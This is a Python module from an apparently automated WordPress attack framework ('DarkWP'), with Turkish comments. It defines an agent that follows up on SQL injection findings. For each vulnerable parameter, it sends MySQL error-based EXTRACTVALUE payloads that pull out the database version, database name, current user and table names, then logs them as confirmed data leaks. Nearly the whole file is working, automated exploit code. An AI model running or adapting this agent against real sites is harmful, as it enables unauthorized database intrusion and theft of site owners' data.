# agents/tier8.py — DarkWP otonomi: SQLi data extraction (MySQL error-based)
import sys, re
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


class SQLiChainAgent(Agent):
    name = "SQLiChainAgent"
    def followup(self, bus, http):
        n = 0
        for f in list(bus.findings):
            if getattr(bus, "stopping", None) and bus.stopping(): break
            cat = (f.get("category") or "").lower()
            if "sql" not in cat: continue
            _tech = (f.get("tech") or "").lower()
            if _tech and _tech != "mysql":
                bus.log("  [sqli-chain] %s icin MySQL payloadlari atlandi" % _tech)
                continue
            if f.get("data_extracted"): continue
            url = f.get("url")
            txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
            m = re.search(r'param[=:]\s*([A-Za-z0-9_\-\[\]]+)', txt)
            param = m.group(1) if m else None
            point = None
            for p in bus.points:
                if p.get("url") == url:
                    if param and param in (p.get("data") or {}): point = p; break
                    if not param and p.get("data"):
                        param = list(p["data"].keys())[0]; point = p; break
            if not point or not param or param not in (point.get("data") or {}): continue
            vals = {}
            payloads = (
                ("version",  "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- "),
                ("database", "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- "),
                ("user",     "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT current_user()),0x7e))-- "),
                ("tables",   "' AND EXTRACTVALUE(1,CONCAT(0x7e,SUBSTRING((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),1,30),0x7e))-- "),
            )
            for key, pl in payloads:
                if getattr(bus, "stopping", None) and bus.stopping(): break
                try:
                    r = dw.inject(http, point, param, pl)
                    if r and r.text:
                        mm = re.search(r'~([^~]{1,200})~', r.text)
                        if mm: vals[key] = mm.group(1).strip()
                except Exception: pass
            if vals:
                ev = "; ".join("%s=%s" % (k, v) for k, v in vals.items())[:500]
                bus.add_finding("SQLi veri sizintisi (extraction)", "Critical", url,
                    detail="param=%s | %s" % (param, ev), evidence=ev,
                    exploited=True, confidence="kesin",
                    how="EXTRACTVALUE error-based", category="SQLi-Data",
                    verification=["error_based", "data_extraction"])
                try: f["data_extracted"] = vals
                except Exception: pass
                n += 1
            if n >= 5: break
        if n: bus.log("  [sqli-chain] %d bulgudan veri cikarildi" % n)
